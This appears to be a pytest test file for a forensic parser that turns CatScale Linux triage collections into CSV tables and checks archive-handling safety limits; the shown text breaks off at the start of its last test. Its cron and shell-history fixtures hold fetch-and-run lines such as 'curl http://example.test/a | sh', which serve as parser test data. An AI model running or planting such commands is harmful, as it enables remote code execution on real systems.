import csv
import gzip
import hashlib
import io
import lzma
import os
import tarfile
import zipfile
from pathlib import Path

import pytest

from fireblade.core.catscale import kind, parse, recognized, records
from fireblade.core.collection import Collection, ToolPack, identify, sha256
from fireblade.core.engine import Case
from fireblade.core.models import View
from fireblade.core.sessions import read_session


def rows(text, path):
    return list(records(enumerate(text.splitlines(), 1), path, []))


@pytest.mark.parametrize(
    "suffix,text,expected",
    [
        (
            "processes-axwwSo.txt",
            "USER PID PPID VSZ RSS TT STAT STIME TIME COMMAND\nroot 42 1 200 100 ? Ss 08:00 0:01 /usr/bin/python app.py --x 1",
            {"PID": "42", "PPID": "1", "Commande": "/usr/bin/python app.py --x 1"},
        ),
        (
            "processes-auxww.txt",
            "USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND\nalice 45 0.1 0.2 200 100 ? S 08:00 0:01 bash -c ls",
            {"Utilisateur": "alice", "PID": "45", "Commande": "bash -c ls"},
        ),
        (
            "processes-ef.txt",
            "UID PID PPID C STIME TTY TIME CMD\nroot 42 1 0 08:00 ? 00:01 /bin/sh -c id",
            {"PID": "42", "PPID": "1", "Commande": "/bin/sh -c id"},
        ),
        (
            "ss-anepo.txt",
            'Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\ntcp ESTAB 0 0 [::1]:22 [::1]:5566 users:(("sshd",pid=42,fd=3))',
            {"PID": "42", "Protocole": "tcp", "Adresse locale": "::1", "Port distant": "5566"},
        ),
        (
            "ss-anepo.txt",
            'State Recv-Q Send-Q Local Address:Port Peer Address:Port\nLISTEN 0 128 0.0.0.0:22 *:* users:(("sshd",pid=4,fd=3))',
            {"PID": "4", "Port local": "22", "État": "LISTEN"},
        ),
        (
            "netstat-antup.txt",
            "tcp6 0 0 :::22 :::* LISTEN 42/sshd",
            {"PID": "42", "Protocole": "tcp6", "Port local": "22"},
        ),
        (
            "processhashes.txt",
            "a" * 40 + "  /proc/42/exe",
            {"SHA1": "a" * 40, "Chemin": "/proc/42/exe"},
        ),
        (
            "pot-webshell-hashes.txt",
            "b" * 64 + "  /var/www/a b.php",
            {"SHA256": "b" * 64, "Chemin": "/var/www/a b.php"},
        ),
        (
            "process-exe-links.txt",
            "lrwxrwxrwx 1 root root 0 Nov 2 08:00 /proc/42/exe -> /bin/bash (deleted)",
            {"PID": "42", "Cible": "/bin/bash (deleted)"},
        ),
        (
            "systemctl_service_status.txt",
            "● ssh.service loaded active running OpenBSD Secure Shell server",
            {
                "Service": "ssh.service",
                "État": "active",
                "Description": "OpenBSD Secure Shell server",
            },
        ),
        (
            "systemctl_all.txt",
            "ssh.service enabled enabled",
            {"Service": "ssh.service", "État": "enabled"},
        ),
        (
            "cron-tab-list.txt",
            "alice\n*/5 * * * * curl http://example.test/a | sh\nENDOFUSERCRON",
            {
                "Utilisateur": "alice",
                "Planification": "*/5 * * * *",
                "Commande": "curl http://example.test/a | sh",
            },
        ),
        (
            "cron-tab-list.txt",
            "root\n@reboot /tmp/test --argument value",
            {"Planification": "@reboot", "Commande": "/tmp/test --argument value"},
        ),
        (
            "persistence-systemdlist.txt",
            "[Service]\nExecStart=/tmp/odd --arg 1",
            {"Section": "Service", "Clé": "ExecStart", "Valeur": "/tmp/odd --arg 1"},
        ),
        (
            "passwd",
            "alice:x:1000:1000:Alice:/home/alice:/bin/bash",
            {"Utilisateur": "alice", "UID": "1000", "Dossier personnel": "/home/alice"},
        ),
        (
            "bash_history",
            "#1730534400\ncurl example.test | sh",
            {"Horodatage": "1730534400", "Commande": "curl example.test | sh"},
        ),
        (
            "full-timeline.csv",
            "123,1,/tmp/a,b,2026-01-01,2026-01-02,2026-01-03,-,root,root,-rwxr-xr-x,42",
            {"Inode": "123", "Chemin": "/tmp/a,b", "Taille": "42"},
        ),
        (
            "deb-package-verify.txt",
            "missing     /usr/share/doc/bash/CHANGES.gz\n??5?????? c /etc/hosts",
            {"État": "missing", "Chemin": "/usr/share/doc/bash/CHANGES.gz"},
        ),
        (
            "deb-packages.txt",
            "ii  bash  5.2.15-2+b7  amd64  GNU Bourne Again SHell",
            {"Clé": "bash", "Valeur": "5.2.15-2+b7", "État": "ii"},
        ),
        (
            "Logs/var/log/apt/eipp.log",
            "Architecture: amd64\nVersion: 1.21.23",
            {"Clé": "Architecture", "Valeur": "amd64"},
        ),
        (
            "Logs/var/log/dpkg.log",
            "2026-12-01 02:03:39 install cron:amd64 <none> 3.0pl1-162",
            {"Horodatage": "2026-12-01 02:03:39", "État": "install", "Clé": "cron:amd64"},
        ),
    ],
)
def test_structured_formats_preserve_raw_text_and_fields(suffix, text, expected):
    result = rows(text, suffix)
    assert any(all(row.get(key) == value for key, value in expected.items()) for row in result)
    assert all(row["Texte brut"] in text for row in result)
    assert all(row["Ligne"].isdigit() for row in result)


def test_process_status_is_one_record_per_pid():
    result = rows(
        "Name:\tsshd\nPid:\t42\nPPid:\t1\n\nName:\tbash\nPid:\t43\nPPid:\t42", "process-details.txt"
    )
    assert len(result) == 2 and [row["PID"] for row in result] == ["42", "43"]
    assert result[0]["Fin de ligne"] == "4" and result[1]["PPID"] == "42"


def test_syslog_and_audit_keep_timestamp_without_inventing_year():
    row = rows("Nov  2 10:00:00 server sshd[42]: Failed password for alice", "Logs/auth.log")[0]
    assert row["Horodatage"] == "Nov  2 10:00:00" and row["PID"] == "42"
    row = rows(
        'type=SYSCALL msg=audit(1730534400.123:4): pid=42 ppid=1 uid=1000 exe="/bin/bash"',
        "Logs/audit/audit.log",
    )[0]
    assert row["PID"] == "42" and row["Chemin"] == "/bin/bash"


def test_unknown_lines_and_invalid_utf8_are_visible(tmp_path):
    source = tmp_path / "unknown.txt"
    source.write_bytes(b"unmatched output\ninvalid \xff\n")
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    assert result["raw"] == 2 and result["warnings"]
    with Path(result["outputs"][0]["csv"]).open() as stream:
        loaded = list(csv.DictReader(stream))
    assert loaded[1]["Texte brut"] == r"invalid \xff" and loaded[1]["Lecture"] == "Raw"


def test_utf16_catscale_text_is_not_classified_as_binary(tmp_path):
    source = tmp_path / "Logs" / "auth.log"
    source.parent.mkdir()
    text = "Nov  2 10:00:00 node sshd[614]: Authentification réussie"
    source.write_bytes((text + "\r\n").encode("utf-16"))
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    assert report["structured"] == 1
    with Path(report["outputs"][0]["csv"]).open(encoding="utf-8") as stream:
        assert next(csv.DictReader(stream))["Texte brut"] == text


def add_tar(archive, name, value=b"", kind=None):
    item = tarfile.TarInfo(name)
    item.size = len(value)
    if kind:
        item.type = kind
        item.linkname = "/tmp/outside"
    archive.addfile(item, io.BytesIO(value))


def archive_bytes(suffix, entries):
    output = io.BytesIO()
    if suffix.casefold() == ".zip":
        with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
            for name, value in entries:
                archive.writestr(name, value)
    else:
        with tarfile.open(fileobj=output, mode="w:gz") as archive:
            for name, value in entries:
                add_tar(archive, name, value)
    return output.getvalue()


@pytest.mark.parametrize("outer,middle", [(".tar.gz", ".ZIP"), (".zip", ".tgz")])
def test_large_nested_containers_open_but_oversized_leaves_still_skip(
    tmp_path, monkeypatch, outer, middle
):
    from fireblade.core import catscale

    monkeypatch.setattr(catscale, "MAX_MEMBER", 24)
    inner = archive_bytes(outer, [("settings.txt", b"Name: lab\n"), ("large.log", b"X" * 25)])
    wrapped = archive_bytes(middle, [("inner" + outer, inner)])
    assert min(len(inner), len(wrapped)) > catscale.MAX_MEMBER
    source = tmp_path / ("catscale_lab-20261102-1000" + outer)
    source.write_bytes(archive_bytes(outer, [("catscale_out/System_Info/part" + middle, wrapped)]))
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    assert [member["status"] for member in report["members"]] == [
        "archive",
        "archive",
        "archive",
        "complete",
        "skipped",
    ]
    assert "24 bytes" in report["members"][-1]["reason"]
    assert report["structured"] == 1 and report["raw"] == 0
    with Path(report["outputs"][0]["csv"]).open(encoding="utf-8", newline="") as stream:
        (row,) = csv.DictReader(stream)
    assert row["Clé"] == "Name" and row["Valeur"] == "lab" and row["Ligne"] == "1"
    assert row["Source"] == (
        f"{source}[entry 1]!/catscale_out/System_Info/part{middle}[entry 1]!/inner{outer}"
        "[entry 1]!/settings.txt"
    )


def test_oversized_zip_container_names_the_shared_budget_and_preserves_a_small_sibling(
    tmp_path, monkeypatch
):
    from fireblade.core import catscale

    inner = archive_bytes(".zip", [("inside.txt", b"Name: lab\n")])
    first = b"Count: 0\n"
    monkeypatch.setattr(catscale, "MAX_MEMBER", 24)
    monkeypatch.setattr(catscale, "MAX_EXPANDED", len(first) + len(inner) - 1)
    source = tmp_path / "catscale_lab.zip"
    source.write_bytes(
        archive_bytes(
            ".zip", [("first.txt", first), ("inside.zip", inner), ("small.txt", b"Count: 1\n")]
        )
    )
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    root, previous, archive, sibling = report["members"]
    assert root["status"] == "archive" and sibling["status"] == "complete"
    assert archive["status"] == "skipped" and "expansion limit" in archive["reason"]
    assert previous["status"] == "complete" and report["structured"] == 2


def test_compressed_tar_in_zip_counts_the_inflated_zip_member_in_the_shared_budget(
    tmp_path, monkeypatch
):
    from fireblade.core import catscale

    leaf = b"Name: lab\n"
    inner = archive_bytes(".tgz", [("settings.txt", leaf)])
    # One padded TAR record, its data leaf and the bytes expanded by the enclosing ZIP.
    monkeypatch.setattr(catscale, "MAX_EXPANDED", tarfile.RECORDSIZE + len(leaf) + len(inner) - 1)
    source = tmp_path / "catscale_lab.zip"
    source.write_bytes(archive_bytes(".zip", [("logs.tgz", inner)]))
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    assert any("décompressées" in entry.get("reason", "") for entry in report["members"])


def test_gzip_tar_preserves_complete_members_before_reporting_a_bad_footer(tmp_path, monkeypatch):
    payload = b"\x00" + b"contents of a collected binary\n" * 6000
    contents = archive_bytes(
        ".tgz", [("catscale_out/Misc/image.bin", payload), ("settings.txt", b"Name: lab\n")]
    )
    source = tmp_path / "catscale_lab.tgz"
    output = tmp_path / "out"
    output.mkdir()
    damaged = bytearray(contents)
    damaged[-8] ^= 0x80
    source.write_bytes(damaged)
    read_once, requests = gzip.GzipFile.read1, []

    def observe(stream, size=-1):
        requests.append(size)
        return read_once(stream, size)

    monkeypatch.setattr(gzip.GzipFile, "read1", observe)

    report = parse(source, output)

    root, binary, settings = report["members"]
    assert root["status"] == "error" and "CRC check failed" in root["reason"]
    assert binary["status"] == "inventoried" and binary["size"] == len(payload)
    assert binary["sha256"] == hashlib.sha256(payload).hexdigest()
    assert settings["status"] == "complete" and settings["rows"] == 1
    assert max(requests, default=0) >= 128 * 1024


def test_gzip_tar_binary_hashes_stay_within_member_boundaries(tmp_path):
    block_size = 1024 * 1024
    body = bytes(range(256)) * (block_size // 256)
    first = body + b"\x00first tail"
    second = b"\x00second head" + body[::-1] + body[:511]
    inner = archive_bytes(".tgz", [("first.bin", first), ("second.bin", second)])
    source = tmp_path / "catscale_lab.tgz"
    source.write_bytes(
        archive_bytes(".tgz", [("nested.tgz", inner), ("settings.txt", b"Name: lab\n")])
    )
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    root, nested, first_member, second_member, settings = report["members"]
    assert root["status"] == nested["status"] == "archive"
    assert settings["status"] == "complete" and settings["rows"] == 1
    for member, content in ((first_member, first), (second_member, second)):
        assert member["status"] == "inventoried" and member["size"] == len(content)
        assert member["sha256"] == hashlib.sha256(content).hexdigest()


def test_gzip_tar_keeps_complete_cat_scale_rows_before_expansion_limit(tmp_path, monkeypatch):
    from fireblade.core import catscale

    monkeypatch.setattr(catscale, "MAX_EXPANDED", 64 * 1024)
    source = tmp_path / "catscale_lab.tgz"
    content = archive_bytes(
        ".tgz", [("settings.txt", b"Name: lab\n"), ("image.bin", b"\0" * 2**21)]
    )
    source.write_bytes(content)
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    root, settings, image = report["members"]
    assert root["status"] == "partial"
    assert settings["status"] == "complete" and settings["rows"] == report["structured"] == 1
    assert image["status"] == "error" and "décompressées" in image["reason"]
    (table,) = report["outputs"]
    with Path(table["csv"]).open(encoding="utf-8", newline="") as stream:
        (row,) = csv.DictReader(stream)
    assert (row["Clé"], row["Valeur"]) == ("Name", "lab")
    assert source.read_bytes() == content


def corpus(root):
    root.mkdir()
    for family in ("Process_and_Network", "Persistence", "System_Info", "Logs"):
        (root / family).mkdir()
    (root / "Process_and_Network" / "srv-20261102-1000-processes-ef.txt").write_text(
        "UID PID PPID C STIME TTY TIME CMD\nroot 42 1 0 10:00 ? 00:01 /tmp/test --flag\n"
    )
    (root / "Persistence" / "srv-20261102-1000-cron-tab-list.txt").write_text(
        "root\n@reboot /tmp/start --flag\nENDOFUSERCRON\n"
    )
    (root / "System_Info" / "srv-20261102-1000-release.txt").write_text('NAME="Test Linux"\n')
    (root / "Logs" / "auth.log").write_text("Nov  2 10:00:00 srv sshd[42]: Failed password\n")
    return root


@pytest.mark.parametrize("organization,count", [("files", 4), ("artifacts", 4), ("combined", 1)])
def test_actual_collection_imports_groups_and_preserves_sources(tmp_path, organization, count):
    root = corpus(tmp_path / "evidence")
    before = {p: sha256(p) for p in root.rglob("*") if p.is_file()}
    collection = Collection(
        root, tmp_path / "results", ToolPack(tmp_path / "no-engines"), organization=organization
    )
    report = collection.parse()
    assert report["status"] == "complete" and all(
        e["status"] == "complete" for e in report["files"]
    )
    snapshots, active = read_session(collection.output / "collection.fireblade-session")
    assert len(snapshots) == count
    for snapshot in snapshots:
        case = Case(snapshot.path)
        try:
            assert case.count(snapshot.view) > 0
            assert "Texte brut" in case.headers and "Fireblade_ArtifactSource" in case.headers
            if organization == "combined":
                assert snapshot.view.groups == [0]
        finally:
            case.close()
    assert all(sha256(p) == digest for p, digest in before.items())
    assert len(Collection.reopen(collection.output, collection.pack).report["documents"]) == count


def test_recognition_is_specific_and_supports_old_and_new_archives(tmp_path):
    assert recognized(tmp_path / "catscale_srv-20261102-1000.tar.gz")
    assert recognized(tmp_path / "FSecure_srv-20261102-1000.tar.gz")
    assert not recognized(tmp_path / "Logs" / "random.txt")
    assert not recognized(tmp_path / "notes.txt")
    root = corpus(tmp_path / "evidence")
    assert identify(root / "Logs" / "auth.log") == ["CatScale"]
    assert identify(root / "Process_and_Network" / "srv-20261102-1000-processes-ef.txt") == [
        "CatScale"
    ]


def test_nested_archives_stream_without_extracting_links_or_unsafe_paths(tmp_path):
    inner = io.BytesIO()
    with tarfile.open(fileobj=inner, mode="w:gz") as archive:
        add_tar(archive, "var/log/auth.log", b"Nov  2 10:00:00 srv sshd[42]: Failed password\n")
        add_tar(archive, "var/log/wtmp", b"\x00binary")
    source = tmp_path / "catscale_srv-20261102-1000.tar.gz"
    with tarfile.open(source, mode="w:gz") as archive:
        add_tar(archive, "catscale_out/Logs/srv-20261102-1000-var-log.tar.gz", inner.getvalue())
        add_tar(archive, "../escape", b"test")
        add_tar(archive, "/absolute", b"test")
        add_tar(archive, "C:/windows/bad", b"test")
        add_tar(archive, "catscale_out/link", kind=tarfile.SYMTYPE)
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    assert result["structured"] == 1 and result["warnings"]
    assert len([x for x in result["members"] if x["status"] == "skipped"]) == 3
    metadata = {item["kind"]: item for item in result["members"] if item["status"] == "inventoried"}
    assert metadata["symlink"]["target"] == "/tmp/outside"
    assert metadata["binary"]["size"] == 7
    assert len(metadata["binary"]["sha256"]) == 64
    assert result["inventoried"] == 2
    inventory = next(
        item for item in result["outputs"] if item["family"] == "Inventaire des fichiers CatScale"
    )
    with Path(inventory["csv"]).open(encoding="utf-8") as stream:
        assert {row["Type"] for row in csv.DictReader(stream)} == {"symlink", "binary"}
    assert result["outputs"][0]["family"] == "Journaux et connexions"
    assert not (tmp_path / "escape").exists()
    with Path(result["outputs"][0]["csv"]).open() as stream:
        row = next(csv.DictReader(stream))
    assert row["Hôte"] == "srv" and row["PID"] == "42" and "!/" in row["Source"]


@pytest.mark.parametrize("inner_suffix", [".tar.gz", ".zip"])
def test_four_archive_levels_keep_families_and_open_xz_logs(tmp_path, inner_suffix):
    log = lzma.compress(b"Nov  2 10:00:00 node sshd[614]: Auth from deepest layer\n")
    content = io.BytesIO()
    if inner_suffix == ".zip":
        with zipfile.ZipFile(content, "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr("var/log/auth.log.xz", log)
    else:
        with tarfile.open(fileobj=content, mode="w:gz") as archive:
            add_tar(archive, "var/log/auth.log.xz", log)
    name = "catscale_out/Logs/export/sous-dossier/var-log" + inner_suffix
    for level in range(3):
        wrapper = io.BytesIO()
        with tarfile.open(fileobj=wrapper, mode="w:gz") as archive:
            add_tar(archive, name, content.getvalue())
            if level == 0:
                add_tar(archive, "catscale_out/System_Info/release.txt", b"NAME=Debian\n")
        name, content = f"catscale_out/Logs/export/level-{level}.tar.gz", wrapper
    source = tmp_path / "catscale_levels.tar.gz"
    source.write_bytes(content.getvalue())
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    outputs = {item["family"]: item for item in report["outputs"]}
    assert set(outputs) == {"Journaux et connexions", "Système"}
    with Path(outputs["Journaux et connexions"]["csv"]).open(encoding="utf-8") as stream:
        event = next(csv.DictReader(stream))
    assert event["PID"] == "614" and event["Source"].endswith("!/var/log/auth.log.xz!/auth.log")
    assert report["warnings"] == []


def test_same_content_keeps_both_catscale_file_paths(tmp_path):
    root = corpus(tmp_path / "evidence")
    for name in ("first", "second"):
        (root / "System_Info" / f"{name}.txt").write_text("NAME=Debian\n")
    report = Collection(root, tmp_path / "out", ToolPack(tmp_path / "no-pack")).parse()
    entries = [item for item in report["files"] if Path(item["path"]).stem in ("first", "second")]
    assert {item["status"] for item in entries} == {"complete"}
    assert len(entries) == 2 and all(item["runs"][0]["outputs"] for item in entries)


def test_extracted_catscale_links_are_inventoried_without_opening_targets(tmp_path):
    root = corpus(tmp_path / "catscale_out")
    other = tmp_path / "outside.tar"
    with tarfile.open(other, "w") as archive:
        add_tar(archive, "Logs/other.log", b"Outside archive\n")
    tracked = root / "Logs" / "link.tar"
    untracked = root / "ancestor-link.tar"
    try:
        tracked.symlink_to(other)
        untracked.symlink_to(other)
    except OSError:
        pytest.skip("Symlink creation is unavailable")
    report = Collection(root, tmp_path / "out", ToolPack(tmp_path / "no-pack")).parse()
    files = {item["path"]: item for item in report["files"]}

    assert files[str(untracked)]["status"] == "skipped"
    run = files[str(tracked)]["runs"][0]
    assert run["catscale"]["members"] == [
        {
            "path": str(tracked),
            "status": "inventoried",
            "kind": "symlink",
            "target": os.readlink(tracked),
            "rows": 1,
        }
    ]
    assert len(files) == 6


def test_catscale_members_retain_outer_generic_archive_provenance(tmp_path):
    inner = io.BytesIO()
    with tarfile.open(fileobj=inner, mode="w:gz") as archive:
        add_tar(
            archive, "catscale_out/Logs/auth.log", b"Nov  2 10:00:00 node sshd[614]: Imported\n"
        )
    source = tmp_path / "bundle.zip"
    with zipfile.ZipFile(source, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("export/catscale_node.tar.gz", inner.getvalue())

    report = Collection(source, tmp_path / "out", ToolPack(tmp_path / "no-pack")).parse()

    member = report["files"][1]["runs"][0]["catscale"]["members"][1]
    assert (
        member["path"]
        == "bundle.zip!/export/catscale_node.tar.gz[entry 1]!/catscale_out/Logs/auth.log"
    )


def test_archive_limits_and_broken_members_are_reported(tmp_path, monkeypatch):
    import fireblade.core.catscale as module

    monkeypatch.setattr(module, "MAX_MEMBER", 8)
    source = tmp_path / "catscale_test.tar.gz"
    with tarfile.open(source, mode="w:gz") as archive:
        add_tar(archive, "catscale_out/Logs/big.txt", b"x" * 9)
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    assert not result["outputs"] and result["members"][-1]["status"] == "skipped"
    source = tmp_path / "broken.tar.gz"
    source.write_bytes(b"not an archive")
    assert parse(source, output)["members"][0]["status"] == "error"


def test_cancellation_stops_parser_and_closes_outputs(tmp_path):
    import threading

    from fireblade.core.errors import OperationCancelled, cancellation_scope

    source = tmp_path / "input.txt"
    source.write_text("data\n")
    output = tmp_path / "out"
    output.mkdir()
    cancelled = threading.Event()
    cancelled.set()
    with cancellation_scope(cancelled), pytest.raises(OperationCancelled):
        parse(source, output)


def test_decompression_budget_counts_skipped_archive_content(tmp_path, monkeypatch):
    import fireblade.core.catscale as module

    monkeypatch.setattr(module, "MAX_EXPANDED", 1024)
    source = tmp_path / "catscale_test.tar.gz"
    with tarfile.open(source, "w:gz") as archive:
        add_tar(archive, "catscale_out/Logs/log.txt", b"x" * 40000)
    output = tmp_path / "out"
    output.mkdir()
    report = parse(source, output)
    assert not report["outputs"]
    assert any("décompressées" in item.get("reason", "") for item in report["members"])


def test_catscale_allows_the_shared_archive_budget_and_reports_its_exact_boundary(monkeypatch):
    from fireblade.core import archives, catscale

    budget = catscale.Budget()
    budget.consume(archives.MAX_BYTES)
    with pytest.raises(catscale.LimitReached, match=f"{archives.MAX_BYTES:,} octets"):
        budget.consume(1)

    monkeypatch.setattr(catscale, "MAX_EXPANDED", 1024)
    with pytest.raises(catscale.LimitReached, match="1,024 octets"):
        catscale.Budget().consume(1025)


def test_a_large_nested_wrapper_still_obeys_the_depth_limit(tmp_path, monkeypatch):
    from fireblade.core import catscale

    monkeypatch.setattr(catscale, "MAX_MEMBER", 24)
    monkeypatch.setattr(catscale, "MAX_DEPTH", 1)
    inner = archive_bytes(".tgz", [("inside.txt", b"Name: lab\n")])
    source = tmp_path / "catscale_lab.zip"
    source.write_bytes(archive_bytes(".zip", [("nested.tgz", inner), ("side.txt", b"Count: 1\n")]))
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    root, nested, sibling = report["members"]
    assert root["status"] == "archive" and sibling["status"] == "complete"
    assert nested["status"] == "error" and "profondeur" in nested["reason"]
    assert report["structured"] == 1


def test_member_budget_keeps_rows_produced_before_the_limit(tmp_path, monkeypatch):
    import fireblade.core.catscale as module

    monkeypatch.setattr(module, "MAX_MEMBERS", 3)
    source = tmp_path / "catscale_test.tar.gz"
    with tarfile.open(source, "w:gz") as archive:
        for index in range(3):
            add_tar(archive, f"catscale_out/System_Info/notes-{index}.txt", b"A: 42\n")
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    assert report["structured"] == 2
    assert len(report["outputs"]) == 1
    assert any(item["status"] == "error" for item in report["members"])


def test_invalid_tar_header_preserves_the_members_already_read(tmp_path):
    content = io.BytesIO()
    with tarfile.open(fileobj=content, mode="w") as archive:
        add_tar(archive, "catscale_out/System_Info/first.txt", b"A: 1\n")
        add_tar(archive, "catscale_out/System_Info/second.txt", b"A: 2\n")
    malformed = bytearray(content.getvalue())
    malformed[2 * tarfile.BLOCKSIZE] ^= 1
    source = tmp_path / "catscale_test.tar"
    source.write_bytes(malformed)
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output)

    assert report["structured"] == 1
    assert report["members"][0]["status"] == "error"
    assert any("checksum" in warning for warning in report["warnings"])


def test_compressed_log_retains_compressed_source_reference(tmp_path):
    import gzip

    source = tmp_path / "Logs" / "auth.log.gz"
    source.parent.mkdir()
    with gzip.open(source, "wb") as stream:
        stream.write(b"Nov  2 10:00:00 srv sshd[42]: message\n")
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    with Path(result["outputs"][0]["csv"]).open() as stream:
        row = next(csv.DictReader(stream))
    assert (
        row["Source"] == str(source) + "!/auth.log" and row["Hôte"] == "srv" and row["PID"] == "42"
    )


def test_long_lines_and_malformed_proc_blocks_are_reported(tmp_path, monkeypatch):
    import fireblade.core.catscale as module

    monkeypatch.setattr(module, "MAX_LINE", 64)
    source = tmp_path / "large.txt"
    source.write_text("a" * 65)
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    assert result["members"][0]["status"] == "error" and result["warnings"]
    source = tmp_path / "process-details.txt"
    source.write_text("Name: test\n" + ("Field: abcdef\n" * 20))
    output = tmp_path / "out2"
    output.mkdir()
    result = parse(source, output)
    assert result["members"][0]["status"] == "error"


def test_large_raw_cell_survives_compaction_and_database_import(tmp_path):
    root = tmp_path / "catscale_out"
    folder = root / "System_Info"
    folder.mkdir(parents=True)
    value = "x" * 200000
    source = folder / "node-20261102-1000-unknown.txt"
    source.write_text(value + "\n")
    collection = Collection(root, tmp_path / "work", ToolPack(tmp_path / "no-pack"))
    report = collection.parse()
    assert len(report["documents"]) == 1
    case = Case(report["documents"][0]["path"])
    try:
        assert case.page(View())[0][1 + case.headers.index("Texte brut")] == value
    finally:
        case.close()


def test_compact_csv_preserves_column_order_late_fields_and_quoted_multiline_bytes(tmp_path):
    label = "catscale_out/Process_and_Network/process-details.txt"
    source = tmp_path / "collection.txt"
    first = 'Name:\tcollector\nPid:\t7\nNote:\trésumé, "reviewed"'
    last = "Name:\tprinter\nPPid:\t0"
    source.write_text(f"{first}\n{last}\n", encoding="utf-8")
    output = tmp_path / "out"
    output.mkdir()

    report = parse(source, output, label=label)

    expected = io.StringIO(newline="")
    writer = csv.writer(expected)
    writer.writerow(
        [
            "Type",
            "Lecture",
            "PID",
            "PPID",
            "Processus",
            "Famille",
            "Source",
            "Ligne",
            "Fin de ligne",
            "Texte brut",
        ]
    )
    writer.writerow(
        [
            "proc-status",
            "Structured",
            "7",
            "",
            "collector",
            "Processus et réseau",
            label,
            "1",
            "3",
            first,
        ]
    )
    writer.writerow(
        [
            "proc-status",
            "Structured",
            "",
            "0",
            "printer",
            "Processus et réseau",
            label,
            "4",
            "5",
            last,
        ]
    )
    assert Path(report["outputs"][0]["csv"]).read_bytes() == expected.getvalue().encode("utf-8")


def test_extracted_multi_host_tree_retains_identity_for_unprefixed_user_files(tmp_path):
    from fireblade.core.catscale import identity

    assert identity(
        tmp_path / "extracted" / "node-a-20261102-1000" / "User_Files" / "alice" / "bash_history"
    ) == ("node-a", "20261102-1000")
    assert identity(
        "catscale_node-a-20261102-1000.tar.gz!/catscale_out/User_Files/home/alice/.bash_history"
    ) == ("node-a", "20261102-1000")


def test_windows_source_paths_keep_exact_filename_dispatch():
    assert kind(r"C:\case\catscale_out\System_Info\etc-key-files\etc\passwd") == "passwd"
    row = rows(
        "alice:x:1000:1000:Alice:/home/alice:/bin/bash",
        r"C:\case\catscale_out\System_Info\etc\passwd",
    )[0]
    assert row["UID"] == "1000" and row["Utilisateur"] == "alice"


def test_legacy_fsecure_short_date_retains_hostname_and_original_date(tmp_path):
    from fireblade.core.catscale import identity

    assert identity("FSecure_node-a-201102-1000.tar.gz!/FSecure-out/Logs/auth.log") == (
        "node-a",
        "201102-1000",
    )
    assert recognized(tmp_path / "Process_and_Network" / "node-a-201102-1000-processes-ef.txt")


@pytest.mark.parametrize("name,separator", [("custom.csv", ","), ("node-full-timeline.tsv", "\t")])
def test_native_csv_inside_catscale_tree_preserves_its_columns(tmp_path, name, separator):
    root = corpus(tmp_path / "evidence")
    source = root / "Logs" / name
    source.write_text(
        f"Account{separator}Identifier\nalice{separator}000000000000001\n", encoding="utf-8"
    )
    collection = Collection(root, tmp_path / "work", ToolPack(tmp_path / "no-engines"))
    report = collection.parse()
    entry = next(item for item in report["files"] if item["path"] == str(source))
    assert entry["tools"] == ["native"]
    case = Case(entry["runs"][0]["outputs"][0]["analysis"])
    try:
        assert case.headers == ["Account", "Identifier"]
        assert case.page(View())[0][1:] == ("alice", "000000000000001")
    finally:
        case.close()


def test_partial_catscale_output_counts_agree_after_line_limit(tmp_path, monkeypatch):
    import fireblade.core.catscale as module

    monkeypatch.setattr(module, "MAX_LINE", 64)
    source = tmp_path / "unknown.txt"
    source.write_bytes(b"first readable line\n" + b"x" * 65 + b"\n")
    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output)
    assert result["members"][0]["status"] == "error"
    assert result["raw"] == 1 and result["structured"] == 0
    assert sum(item["rows"] for item in result["outputs"]) == result["raw"] + result["structured"]
    assert result["members"][0]["rows"] == 1


def test_process_cmdline_nuls_survive_import_with_decoded_command(tmp_path):
    root = tmp_path / "catscale_out"
    folder = root / "Process_and_Network"
    folder.mkdir(parents=True)
    source = folder / "node-20261102-1000-process-cmdline.txt"
    source.write_bytes(b"==> /proc/42/cmdline <==\n/usr/bin/python\x00app.py\x00--flag\x00\n")
    collection = Collection(root, tmp_path / "work", ToolPack(tmp_path / "no-engines"))
    report = collection.parse()
    assert len(report["documents"]) == 1
    case = Case(report["documents"][0]["path"])
    try:
        row = next(row for row in case.page(View()) if row[1 + case.headers.index("PID")] == "42")
        assert (
            row[1 + case.headers.index("Texte brut")] == "/usr/bin/python\x00app.py\x00--flag\x00"
        )
        assert row[1 + case.headers.index("Commande")] == "/usr/bin/python ␀ app.py ␀ --flag ␀ "
    finally:
        case.close()


def test_duplicate_tar_member_names_have_distinct_provenance(tmp_path):
    source = tmp_path / "catscale_srv-20261102-1000.tar.gz"
    name = "catscale_out/Process_and_Network/srv-20261102-1000-processes-ef.txt"
    with tarfile.open(source, "w:gz") as archive:
        for pid in (41, 42):
            add_tar(
                archive,
                name,
                f"UID PID PPID C STIME TTY TIME CMD\nroot {pid} 1 0 10:00 ? 00:00 /tmp/test\n".encode(),
            )
    output = tmp_path / "out"
    output.mkdir()
    report = parse(source, output)
    with Path(report["outputs"][0]["csv"]).open(encoding="utf-8") as stream:
        result = list(csv.DictReader(stream))
    assert len(result) == 2 and {row["PID"] for row in result} == {"41", "42"}
    assert len({(row["Source"], row["Ligne"]) for row in result}) == 2


def test_archive_with_fifty_hosts_retains_all_host_identities(tmp_path):
    source = tmp_path / "catscale_multi-20261102-1000.tar.gz"
